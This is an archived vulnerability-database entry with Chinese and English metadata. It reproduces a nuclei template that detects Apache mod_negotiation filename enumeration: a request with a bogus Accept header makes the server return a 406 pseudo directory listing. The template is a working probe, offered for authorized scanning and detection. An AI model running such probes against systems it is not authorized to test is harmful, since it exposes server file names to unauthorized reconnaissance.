---
title: 'apache-filename-enum: Apache Filename Enumeration'
cve: ''
severity: 低危
type: ''
vendor: apache
product: Apache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apache/apache-filename-enum.yaml
biupoc_url: https://poc.biu.life/ti/f4LV7lCbGRYveuFUk2UQ6tXLFxRG9y0qbedcvbuPSs5xmRqKhyvYDlpZ7VUzcxslyPOpgcQ0LnFZRN8Fv7k2
references:
- https://www.youtube.com/watch?v=dZCZvKHLyFM
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/bhavesh-pardhi/One-Liner
- https://www.acunetix.com/vulnerabilities/web/apache-mod_negotiation-filename-bruteforcing/
- https://securityhorror.blogspot.com/2015/02/apache-modnegotiation-filename.html
- https://security.stackexchange.com/questions/52596/techniques-for-enumerating-enabled-apache-modules
- https://www.tenable.com/plugins/nessus/10766
---

# apache-filename-enum: Apache Filename Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f4LV7lCbGRYveuFUk2UQ6tXLFxRG9y0qbedcvbuPSs5xmRqKhyvYDlpZ7VUzcxslyPOpgcQ0LnFZRN8Fv7k2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Apache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

If the client provides an invalid Accept header, the server will respond with a 406 Not Acceptable error containing a pseudo directory listing.

## PoC

```yaml
id: apache-filename-enum

info:
  name: Apache Filename Enumeration
  author: geeknik
  severity: low
  description: If the client provides an invalid Accept header, the server will respond with a 406 Not Acceptable error containing a pseudo directory listing.
  reference:
    - https://hackerone.com/reports/210238
    - https://www.acunetix.com/vulnerabilities/web/apache-mod_negotiation-filename-bruteforcing/
  metadata:
    max-request: 1
  tags: apache,misconfig,hackerone,vuln

http:
  - method: GET

    headers:
      Accept: "fake/value"
    path:
      - "{{BaseURL}}/index"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 406

      - type: word
        words:
          - "Not Acceptable"
          - "Available variants:"
          - "<address>Apache Server at"
        condition: and
# digest: 490a0046304402207f982ee48d27ad07f6e8e9882292f013f9152f90b48454da5103b116869da0910220365d5d117a7bf0ba115cf87332612a045fcb362934b79f8befa6faa34fa00f2e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-filename-enum-apache-filename-enumeration.yaml`](../../pocs/2025/2025_apache-filename-enum-apache-filename-enumeration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/apache/apache-filename-enum.yaml
- https://www.youtube.com/watch?v=dZCZvKHLyFM
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/bhavesh-pardhi/One-Liner
- https://www.acunetix.com/vulnerabilities/web/apache-mod_negotiation-filename-bruteforcing/
- https://securityhorror.blogspot.com/2015/02/apache-modnegotiation-filename.html
- https://security.stackexchange.com/questions/52596/techniques-for-enumerating-enabled-apache-modules
- https://www.tenable.com/plugins/nessus/10766
